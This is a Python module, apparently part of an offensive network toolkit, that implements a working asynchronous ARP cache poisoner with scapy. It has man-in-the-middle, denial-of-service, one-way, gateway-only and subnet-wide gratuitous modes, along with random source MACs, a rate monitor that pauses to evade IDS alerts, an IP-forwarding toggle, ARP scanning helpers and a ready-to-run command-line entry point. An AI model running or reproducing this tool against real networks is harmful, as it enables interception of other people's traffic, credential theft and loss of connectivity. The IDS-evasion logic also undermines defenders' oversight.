"""ARP cache poisoning — async MitM, DoS, one-way, and gateway-only modes."""

from __future__ import annotations

import asyncio
import random
import time
from typing import Optional, List, TYPE_CHECKING

from rich.console import Console
from rich.live import Live
from rich.table import Table
from rich.panel import Panel
from rich import box

if TYPE_CHECKING:
    from core.session import Session

console = Console()

ARP_STORM_THRESHOLD = 500  # packets/sec before auto-pause


class ARPSpoofer:
    """
    Async ARP cache poisoner supporting four modes:

    - mitm        : poison victim ↔ gateway — full bidirectional traffic intercept
    - dos         : poison victim only with a fake/dead MAC — kills connectivity
    - oneway      : poison victim only — captures outbound traffic
    - gateway_only: poison gateway only — intercepts inbound traffic to victim

    Uses asyncio.sleep() throughout; scapy sendp() is run in an executor to
    avoid blocking the event loop on busy sends.
    """

    def __init__(self, session: "Session") -> None:
        self.session = session
        self._stop_event = asyncio.Event()
        self._packets_sent = 0
        self._start_time = time.time()

    # ── Public API ─────────────────────────────────────────────────────────

    async def start(self) -> None:
        """Main ARP spoofing coroutine. Runs until stop() or Ctrl+C."""
        session = self.session
        console.print(f"\n  [bold cyan]ARP Spoofer[/bold cyan] — mode=[yellow]{session.arp_mode}[/yellow]")
        console.print(f"  Target:  [white]{session.target_ip}[/white] ({session.target_mac})")
        console.print(f"  Gateway: [white]{session.gateway_ip}[/white] ({session.gateway_mac})")
        console.print(f"  Iface:   [white]{session.iface}[/white]\n")

        if "arp_spoof" not in session.attacks_run:
            session.attacks_run.append("arp_spoof")

        if session.arp_mode == "mitm":
            await self._enable_ip_forwarding()

        try:
            await asyncio.gather(
                self._poison_loop(),
                self._arp_storm_monitor(),
            )
        finally:
            await self._restore()
            if session.arp_mode == "mitm":
                await self._disable_ip_forwarding()

    async def stop(self) -> None:
        """Signal the poison loop to stop and restore ARP tables."""
        self._stop_event.set()

    # ── Poison Loop ────────────────────────────────────────────────────────

    async def _poison_loop(self) -> None:
        """Send ARP poison packets every 2 seconds."""
        loop = asyncio.get_event_loop()
        while not self._stop_event.is_set():
            await loop.run_in_executor(None, self._send_poison_packets)
            self.session.stats.arp_sent += self._packets_per_round()
            self._packets_sent += self._packets_per_round()
            self.session.log_event(
                f"ARP poison — {self.session.target_ip} ← {self.session.arp_mode}"
            )
            try:
                await asyncio.wait_for(
                    asyncio.shield(self._stop_event.wait()), timeout=2.0
                )
            except asyncio.TimeoutError:
                pass

    def _packets_per_round(self) -> int:
        """Number of packets sent per poison round (varies by mode)."""
        return 2 if self.session.arp_mode == "mitm" else 1

    def _send_poison_packets(self) -> None:
        """Build and send ARP poison packets (runs in executor thread)."""
        try:
            from scapy.all import Ether, ARP, sendp
        except ImportError:
            console.print("  [red]Scapy not available[/red]")
            return

        s = self.session
        src_mac = self._pick_source_mac()

        if s.arp_mode in ("mitm", "oneway"):
            # Tell victim: "gateway is at our MAC"
            pkt_v = (
                Ether(dst=s.target_mac, src=src_mac)
                / ARP(op=2, pdst=s.target_ip, hwdst=s.target_mac,
                      psrc=s.gateway_ip, hwsrc=src_mac)
            )
            sendp(pkt_v, iface=s.iface, verbose=False)

        if s.arp_mode in ("mitm", "gateway_only"):
            # Tell gateway: "victim is at our MAC"
            pkt_g = (
                Ether(dst=s.gateway_mac, src=src_mac)
                / ARP(op=2, pdst=s.gateway_ip, hwdst=s.gateway_mac,
                      psrc=s.target_ip, hwsrc=src_mac)
            )
            sendp(pkt_g, iface=s.iface, verbose=False)

        if s.arp_mode == "dos":
            # Use a dead/fake MAC so victim's packets go nowhere
            dead_mac = "de:ad:be:ef:00:00"
            pkt = (
                Ether(dst=s.target_mac, src=dead_mac)
                / ARP(op=2, pdst=s.target_ip, hwdst=s.target_mac,
                      psrc=s.gateway_ip, hwsrc=dead_mac)
            )
            sendp(pkt, iface=s.iface, verbose=False)

        if s.gratuitous:
            self._send_gratuitous(src_mac)

    def _send_gratuitous(self, src_mac: str) -> None:
        """Broadcast gratuitous ARP — affects all hosts on the subnet."""
        try:
            from scapy.all import Ether, ARP, sendp
            s = self.session
            pkt = (
                Ether(dst="ff:ff:ff:ff:ff:ff", src=src_mac)
                / ARP(op=2, pdst="255.255.255.255", hwdst="ff:ff:ff:ff:ff:ff",
                      psrc=s.gateway_ip, hwsrc=src_mac)
            )
            sendp(pkt, iface=s.iface, verbose=False)
        except Exception:
            pass

    def _pick_source_mac(self) -> str:
        """Return a source MAC — random if mac_randomize is enabled."""
        if self.session.mac_randomize:
            return ":".join(f"{random.randint(0, 255):02x}" for _ in range(6))
        return self.session.attacker_mac or "aa:bb:cc:dd:ee:ff"

    # ── ARP Storm Detection ────────────────────────────────────────────────

    async def _arp_storm_monitor(self) -> None:
        """
        Monitor ARP rate on the interface.

        If >500 ARP packets/sec detected, pause poisoning for 5s and warn.
        This avoids triggering IDS threshold alerts.
        """
        try:
            from scapy.all import AsyncSniffer
        except ImportError:
            return

        count_holder = [0]

        def _count(pkt):
            try:
                from scapy.all import ARP
                if pkt.haslayer(ARP):
                    count_holder[0] += 1
            except Exception:
                pass

        sniffer = AsyncSniffer(
            iface=self.session.iface or None,
            filter="arp",
            prn=_count,
            store=False,
        )
        sniffer.start()

        try:
            while not self._stop_event.is_set():
                await asyncio.sleep(1.0)
                rate = count_holder[0]
                count_holder[0] = 0
                if rate > ARP_STORM_THRESHOLD:
                    console.print(
                        f"  [bold yellow]⚠ ARP storm detected ({rate}/s)! "
                        f"Pausing 5s to avoid IDS...[/bold yellow]"
                    )
                    self.session.log_event(f"ARP storm: {rate}/s — paused")
                    await asyncio.sleep(5.0)
        finally:
            try:
                sniffer.stop()
            except Exception:
                pass

    # ── Restore ────────────────────────────────────────────────────────────

    async def _restore(self) -> None:
        """
        Send 5 genuine ARP replies to restore victim and gateway tables.

        Always called in the finally block — even on exception or Ctrl+C.
        """
        console.print("  [*] Restoring ARP tables...")
        loop = asyncio.get_event_loop()
        await loop.run_in_executor(None, self._send_restore_packets)
        console.print("  [green]✓ ARP tables restored[/green]")

    def _send_restore_packets(self) -> None:
        """Send 5x genuine ARP replies to victim and gateway."""
        try:
            from scapy.all import Ether, ARP, sendp
            s = self.session
            for _ in range(5):
                if s.target_mac and s.gateway_mac:
                    pkt_v = (
                        Ether(dst=s.target_mac, src=s.gateway_mac)
                        / ARP(op=2, pdst=s.target_ip, hwdst=s.target_mac,
                              psrc=s.gateway_ip, hwsrc=s.gateway_mac)
                    )
                    sendp(pkt_v, iface=s.iface, verbose=False)

                    pkt_g = (
                        Ether(dst=s.gateway_mac, src=s.target_mac)
                        / ARP(op=2, pdst=s.gateway_ip, hwdst=s.gateway_mac,
                              psrc=s.target_ip, hwsrc=s.target_mac)
                    )
                    sendp(pkt_g, iface=s.iface, verbose=False)
                time.sleep(0.1)
        except Exception as e:
            console.print(f"  [yellow]Restore warning: {e}[/yellow]")

    # ── IP Forwarding ──────────────────────────────────────────────────────

    async def _enable_ip_forwarding(self) -> None:
        """Enable kernel IP forwarding (Linux only)."""
        import platform
        if platform.system() != "Linux":
            return
        try:
            proc = await asyncio.create_subprocess_shell(
                "echo 1 > /proc/sys/net/ipv4/ip_forward",
                stdout=asyncio.subprocess.DEVNULL,
                stderr=asyncio.subprocess.DEVNULL,
            )
            await proc.wait()
            self.session.ip_forwarding_enabled = True
            console.print("  [green]✓ IP forwarding enabled[/green]")
        except Exception as e:
            console.print(f"  [yellow]Could not enable IP forwarding: {e}[/yellow]")

    async def _disable_ip_forwarding(self) -> None:
        """Disable kernel IP forwarding (Linux only)."""
        import platform
        if platform.system() != "Linux":
            return
        try:
            proc = await asyncio.create_subprocess_shell(
                "echo 0 > /proc/sys/net/ipv4/ip_forward",
                stdout=asyncio.subprocess.DEVNULL,
                stderr=asyncio.subprocess.DEVNULL,
            )
            await proc.wait()
            self.session.ip_forwarding_enabled = False
            console.print("  [green]✓ IP forwarding disabled[/green]")
        except Exception as e:
            console.print(f"  [yellow]Could not disable IP forwarding: {e}[/yellow]")


# ── Helpers ────────────────────────────────────────────────────────────────

def resolve_mac(ip: str, iface: str) -> Optional[str]:
    """
    Resolve an IP to its MAC address via ARP request.

    Returns the MAC string or None on timeout.
    """
    try:
        from scapy.all import Ether, ARP, srp
        ans, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
            iface=iface,
            timeout=3,
            verbose=False,
        )
        if ans:
            return ans[0][1].hwsrc
    except Exception:
        pass
    return None


def scan_network(cidr: str, iface: str) -> List[dict]:
    """
    ARP scan a CIDR range.

    Returns list of {ip, mac} dicts for all responding hosts.
    """
    try:
        from scapy.all import Ether, ARP, srp
        ans, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=cidr),
            iface=iface,
            timeout=5,
            verbose=False,
        )
        return [{"ip": r[1].psrc, "mac": r[1].hwsrc} for r in ans]
    except Exception:
        return []


def get_attacker_mac(iface: str) -> str:
    """Return the MAC address of the attacker's interface."""
    try:
        from scapy.all import get_if_hwaddr
        return get_if_hwaddr(iface)
    except Exception:
        return "aa:bb:cc:dd:ee:ff"


def get_attacker_ip(iface: str) -> str:
    """Return the IP address of the attacker's interface."""
    try:
        from scapy.all import get_if_addr
        return get_if_addr(iface)
    except Exception:
        return "0.0.0.0"


if __name__ == "__main__":
    import sys
    from core.session import new_session

    s = new_session()
    s.iface      = sys.argv[1] if len(sys.argv) > 1 else "eth0"
    s.target_ip  = sys.argv[2] if len(sys.argv) > 2 else ""
    s.gateway_ip = sys.argv[3] if len(sys.argv) > 3 else ""
    s.arp_mode   = sys.argv[4] if len(sys.argv) > 4 else "mitm"

    if s.target_ip:
        s.target_mac = resolve_mac(s.target_ip, s.iface) or ""
    if s.gateway_ip:
        s.gateway_mac = resolve_mac(s.gateway_ip, s.iface) or ""
    s.attacker_mac = get_attacker_mac(s.iface)

    spoofer = ARPSpoofer(s)
    try:
        asyncio.run(spoofer.start())
    except KeyboardInterrupt:
        print("\nStopped.")
